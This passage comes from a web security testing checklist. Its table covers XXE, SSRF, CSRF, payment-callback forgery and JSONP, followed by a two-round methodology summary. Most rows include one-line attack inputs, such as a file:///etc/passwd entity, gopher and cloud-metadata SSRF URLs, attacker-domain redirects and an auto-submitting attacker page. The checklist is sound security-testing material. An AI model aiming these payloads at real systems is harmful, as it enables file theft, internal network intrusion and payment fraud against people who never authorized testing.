| XML parsers disable external entities / DTD loading / parameter entities | Otherwise one line `<!ENTITY x SYSTEM "file:///etc/passwd">` is arbitrary file read | Inject XML with `<!DOCTYPE>` and a `SYSTEM` entity into the body and see whether `/etc/passwd` is reflected |
| XXE blind: when the response does not reflect, still check through out-of-band channels | No reflection ≠ not vulnerable; OOB still exfiltrates data | Configure a DTD on Burp Collaborator / DNSLog, build parameter entities and listen for the target's outbound request |
| Any "import URL / fetch image / webhook callback / preview link" endpoint blocks `file://` / `gopher://` / `dict://` / `jar://` / `php://` | Otherwise full SSRF: local file read, internal network attack, command execution | Change the URL to `file:///etc/passwd`, `gopher://127.0.0.1:6379/_INFO`, `http://169.254.169.254/` and watch the response or OOB |
| URL input is "DNS-resolved, then validated after resolution"; resolution to internal IPs / reserved ranges is rejected | String matching alone is bypassed by DNS rebinding or `127.0.0.1.nip.io` | Send SSRF with `http://attacker.tld` (A record pointing at 169.254.169.254), redirect to the internal network and see whether it connects |
| URLs followed on redirect go through the same SSRF validation; "first hop legal → 302 → internal" is blocked | Most SSRF works via a 302 springboard | Have the attacker domain return `302 Location: http://127.0.0.1:8500/` and see whether the target follows |
| State-changing endpoints (payment, withdrawal, password change, email change, data deletion) have Anti-CSRF token + SameSite + Origin/Referer | Missing any one lets a malicious page trigger them silently | Write an attacker.html with an auto-submitting form pointing at the target endpoint; visit it while logged in and see whether it fires |
| Webhook / payment callback / third-party notification endpoints verify signature + timestamp + source IP allowlist | Otherwise payment-success notifications can be forged locally | Capture a real callback, modify the order number/amount locally, POST it to the callback URL and check the order status |
| JSONP callbacks and cross-origin read endpoints do not return sensitive user data | JSONP can be pulled cross-origin via `<script>` → SOP bypass | On an attacker page use `<script src="https://target/api/jsonp?cb=x">` and see whether user data comes back |
| Outbound requests follow an "allowlist + egress firewall" policy | Internal assets can be reached and cloud metadata / internal middleware attacked | Probe cloud metadata with `http://169.254.169.254/latest/meta-data/` (AWS) / `http://metadata.google.internal/` |
| Blind-injection classes come with an out-of-band platform by default (DNSLog / Collaborator / interactsh) | Relying on reflection alone misses blind spots | Embed a random subdomain in the payload and monitor whether the domain is resolved |

Reference: SKILL.md §11.9.

---

## 15. Methodology Summary

Run at least two rounds on every project:

1. **Round one**: run sections 0~14 top to bottom, try every line, tick mechanically.
2. **Round two**: take the items that went red in round one (suspected vulnerabilities) through the [three follow-up questions in METHODOLOGY.md §6.1](./METHODOLOGY.md) and run business-side validation on each (did the VIP actually increase? was someone else's money actually debited? did data actually come back that should not have?).

When reporting, sort by "business impact > technical detail": financial loss / account takeover / privacy leak → privilege escalation / information disclosure → DoS / UX defect.

---

## References

- [METHODOLOGY.md](./METHODOLOGY.md) — five-phase methodology / one-page decision tree
- [SKILL.md](./SKILL.md) — business logic vulnerability attack playbook
- [SCENARIOS.md](./SCENARIOS.md) — detailed scenarios for payment / race / password recovery / enumeration / upload
- Distilled source material (external): business logic vulnerability PDF course / business logic vulnerability checklist course / business logic vulnerability audit course recordings / 2022 business logic vulnerability special-topic course
